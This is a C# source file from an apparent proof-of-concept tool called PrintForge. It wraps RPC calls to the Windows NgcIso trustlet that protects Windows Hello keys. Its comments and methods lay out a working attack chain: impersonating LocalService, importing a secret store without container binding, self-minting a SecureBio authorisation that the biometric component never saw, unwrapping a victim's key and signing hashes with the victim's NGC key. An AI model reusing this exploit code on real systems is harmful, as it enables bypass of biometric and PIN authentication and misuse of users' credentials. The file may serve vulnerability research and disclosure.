using NtCoreLib.Ndr.Marshal;
using System;

namespace PrintForge.RPC {

    //  Concrete INgcIsoOps bound to the NgcIso trustlet's ALPC endpoint.
    //  Caller must already be impersonating LocalService.  This is a trimmed
    //  copy of PrintSwap's NgcIsoOps with the Finding-E methods added
    //  (GetAuthorizationNonce, AuthenticateSecureBio, OpenKey, SignHash) and
    //  nothing removed that the forge chain uses.
    internal sealed class NgcIsoOps : INgcIsoOps, IDisposable {

        const string Endpoint = @"\RPC Control\NgcTrustletChannel";

        public static bool Verbose { get; set; }

        readonly Ngc.NgcIsoClientTpmSupport _c = new Ngc.NgcIsoClientTpmSupport();

        public NgcIsoOps() {
            if (Environment.GetEnvironmentVariable("PRINTFORGE_NDR_TRACE") == "1")
                _c.DefaultTraceFlags = NtCoreLib.Win32.Rpc.Transport.RpcTransportTraceFlags.All;
            _c.Connect(Endpoint);

            //  PIN AuthenticateProtector drives TPM unseal over an RPC callback;
            //  without InitializeTpm the trustlet returns NTE_INCORRECT_PASSWORD.
            var hr = _c.s_NgcIsoInitializeTpm(_c.TbsHandle());
            if (hr < 0)
                throw new InvalidOperationException($"s_NgcIsoInitializeTpm failed hr=0x{hr:x8}");
        }

        //  Opaque IntPtr tokens <-> real NdrContextHandles.
        readonly System.Collections.Generic.Dictionary<IntPtr, NdrContextHandle> _ctxByToken
            = new System.Collections.Generic.Dictionary<IntPtr, NdrContextHandle>();
        NdrContextHandle _lastCtx;

        NdrContextHandle Resolve(IntPtr token) {
            if (_ctxByToken.TryGetValue(token, out var h)) { _lastCtx = h; return h; }
            return _lastCtx;
        }
        void Track(IntPtr token, NdrContextHandle ctx) { _ctxByToken[token] = ctx; _lastCtx = ctx; }
        static IntPtr CtxToHandle(NdrContextHandle h) => new IntPtr(h.Uuid.GetHashCode());

        // ── container lifecycle ───────────────────────────────────────────
        public IntPtr AddNewContainer(Guid containerId) {
            Check(_c.s_NgcIsoAddNewContainer(containerId, out var ctx), nameof(_c.s_NgcIsoAddNewContainer));
            var token = CtxToHandle(ctx);
            Track(token, ctx);
            return token;
        }

        public IntPtr OpenContainer(Guid containerId) {
            Check(_c.s_NgcIsoOpenContainer(containerId, out var ctx), nameof(_c.s_NgcIsoOpenContainer));
            var token = CtxToHandle(ctx);
            Track(token, ctx);
            return token;
        }

        public string GetTpmKspKeyName(IntPtr ctx, byte[] vtl1AuthBlob) {
            Resolve(ctx);
            Check(_c.s_NgcIsoGetTpmKspKeyName(_lastCtx, vtl1AuthBlob.Length, vtl1AuthBlob, out var name),
                  nameof(_c.s_NgcIsoGetTpmKspKeyName));
            return name;
        }

        public void FinalizeContainer(IntPtr ctx, out long ticket1, out long ticket2) {
            Resolve(ctx);
            long? t1 = 0, t2 = 0;
            Check(_c.s_NgcIsoFinalizeContainer(_lastCtx, ref t1, ref t2), nameof(_c.s_NgcIsoFinalizeContainer));
            ticket1 = t1 ?? 0;
            ticket2 = t2 ?? 0;
        }

        public void RemoveContainer(IntPtr ctx) {
            Check(_c.s_NgcIsoRemoveContainer(Resolve(ctx)), nameof(_c.s_NgcIsoRemoveContainer));
            _ctxByToken.Remove(ctx);
        }

        public void CloseContainer(ref IntPtr ctx) {
            var h = Resolve(ctx);
            Check(_c.s_NgcIsoCloseContainer(ref h), nameof(_c.s_NgcIsoCloseContainer));
            _ctxByToken.Remove(ctx);
            ctx = IntPtr.Zero;
        }

        // ── Gap 1 — ImportSecretStore (no container AAD) ──────────────────
        public void ImportSecretStore(IntPtr ctx, uint protectorId, byte[] encryptedCborBlob) {
            var container = Resolve(ctx);
            Check(_c.s_NgcIsoCreateBuffer(encryptedCborBlob.Length, out var buffer),
                  nameof(_c.s_NgcIsoCreateBuffer));
            try {
                Check(_c.s_NgcIsoImportData(buffer, encryptedCborBlob.Length, encryptedCborBlob, out _),
                      nameof(_c.s_NgcIsoImportData));
                var pIdBytes = BitConverter.GetBytes((int)protectorId);
                Check(_c.s_NgcIsoContainerImportBuffer(container, buffer,
                        new NdrEnum16(2),         // 2 = ImportSecretStore
                        4, pIdBytes, out _),
                      nameof(_c.s_NgcIsoContainerImportBuffer));
            } finally {
                try { _c.s_NgcIsoCloseBuffer(ref buffer); } catch { }
            }
        }

        // ── PIN protector + auth ──────────────────────────────────────────
        public byte[] AddPinProtector(IntPtr ctx, byte[] pinUtf8) {
            Resolve(ctx);
            Check(_c.s_NgcIsoAddProtector(_lastCtx,
                    new NdrEnum16(1),             // 1 = PIN
                    0, 0, pinUtf8.Length, pinUtf8,
                    out var blobLen, out var blob),
                  nameof(_c.s_NgcIsoAddProtector) + " (PIN)");
            return Trim(blob, blobLen);
        }

        public void AuthenticatePin(IntPtr ctx, byte[] pinUtf8, out long cacheTicket, out long txTicket) {
            Resolve(ctx);
            long? txRef = 0;
            Check(_c.s_NgcIsoAuthenticateProtector(_lastCtx,
                    new NdrEnum16(1),             // 1 = PIN
                    pinUtf8.Length, pinUtf8,
                    out var status, out cacheTicket, ref txRef),
                  nameof(_c.s_NgcIsoAuthenticateProtector));
            if (status != 0)
                throw new InvalidOperationException($"AuthenticateProtector(PIN) status=0x{status:x8}");
            if (txRef == null || txRef.Value == 0)
                throw new InvalidOperationException(
                    "AuthenticateProtector(PIN) succeeded but transaction ticket wasn't populated.");
            txTicket = txRef.Value;
        }

        // ── Finding E, part 1 — register S_bio in NgcIso's global vector ──
        public byte[] GetAuthorizationNonce() {
            Check(_c.s_NgcIsoGetAuthorizationNonce(out var size, out var nonce),
                  nameof(_c.s_NgcIsoGetAuthorizationNonce));
            var s = Trim(nonce, size);
            if (s.Length != 16)
                throw new InvalidOperationException(
                    $"GetAuthorizationNonce returned {s.Length} bytes, expected 16 (S_bio).");
            return s;
        }

        // ── Gap 2 — AddSecureBioProtector EXISTING branch signs the blob ──
        public byte[] AddSecureBioProtector(IntPtr ctx, long ticket1, long ticket2, byte[] S_bio16) {
            if (S_bio16 == null || S_bio16.Length != 16)
                throw new ArgumentException("S_bio must be 16 bytes", nameof(S_bio16));
            Resolve(ctx);
            var hr = _c.s_NgcIsoAddProtector(_lastCtx,
                        new NdrEnum16(7),         // 7 = SecureBio
                        ticket1, ticket2, 16, S_bio16,
                        out var blobLen, out var packedBlob);
            if (hr < 0)
                throw new InvalidOperationException($"s_NgcIsoAddProtector(SecureBio) failed hr=0x{hr:x8}");
            if (packedBlob == null || packedBlob.Length == 0 || blobLen == 0)
                throw new InvalidOperationException(
                    $"AddSecureBioProtector returned empty blob (len={blobLen}) — expected packed " +
                    "[total|sigLen|S_bio|nonce_V|NgcIsoSig].");
            return Trim(packedBlob, blobLen);
        }

        // ── Finding E, part 2 — feed the self-minted blob to type=7 auth ──
        //  Returns the trustlet status.  status==0 with populated tickets is
        //  the proof: the victim's SEK unwrapped (DecryptAndCacheSecrets ran)
        //  from a SecureBio authorisation BioIso never touched.
        public int AuthenticateSecureBio(IntPtr ctx, byte[] authzBlob,
                                         out long cacheTicket, out long txTicket) {
            Resolve(ctx);
            long? txRef = 0;
            var hr = _c.s_NgcIsoAuthenticateProtector(_lastCtx,
                        new NdrEnum16(7),         // 7 = SecureBio
                        authzBlob.Length, authzBlob,
                        out var status, out cacheTicket, ref txRef);
            if (hr < 0)
                throw new InvalidOperationException($"s_NgcIsoAuthenticateProtector(SecureBio) transport hr=0x{hr:x8}");
            txTicket = txRef ?? 0;
            return status;
        }

        // ── sign with a victim NGC key (Shwmae NgcKeyESS.Sign layout) ─────
        //  s_NgcIsoSignHash(ctx, ticket, keyType, alg, cacheType,
        //                   vtl1AuthBlob.Length, vtl1AuthBlob,
        //                   vtl0Blob.Length, vtl0Blob, null,
        //                   hash.Length, hash, hashType, 0, null,
        //                   out _, out _, out sigLen, out signature, out status)
        public byte[] SignHash(IntPtr ctx, long ticket,
                               int keyType, int algorithm, int cacheType,
                               byte[] vtl1AuthBlob, byte[] vtl0Blob,
                               byte[] hash, int hashType) {
            Resolve(ctx);
            var hr = _c.s_NgcIsoSignHash(_lastCtx,
                        ticket,
                        keyType, algorithm, cacheType,
                        vtl1AuthBlob.Length, vtl1AuthBlob,
                        vtl0Blob.Length, vtl0Blob,
                        null,                       // p9  Struct_2 (unused)
                        hash.Length, hash,
                        hashType, 0, null,          // p12 hashType, p13 0, p14 null
                        out _, out _,               // p15, p16
                        out var sigLen, out var signature,
                        out var status);            // p17 sigLen, p18 sig, p19 status
            if (hr < 0)
                throw new InvalidOperationException($"s_NgcIsoSignHash transport hr=0x{hr:x8}");
            if (status != 0)
                throw new InvalidOperationException($"s_NgcIsoSignHash status=0x{status:x8}");
            return Trim(signature, sigLen);
        }

        // ── helpers ───────────────────────────────────────────────────────
        static byte[] Trim(byte[] b, int len) {
            if (b == null) return Array.Empty<byte>();
            if (len > 0 && len < b.Length) {
                var t = new byte[len];
                Buffer.BlockCopy(b, 0, t, 0, len);
                return t;
            }
            return b;
        }

        static void Check(int hr, string what) {
            if (hr < 0) throw new InvalidOperationException($"{what} failed hr=0x{hr:x8}");
        }

        public void Dispose() { try { _c.Dispose(); } catch { } }
    }

    internal static class OpsFactory {
        public static INgcIsoOps CreateNgcIsoOps() => new NgcIsoOps();
    }
}
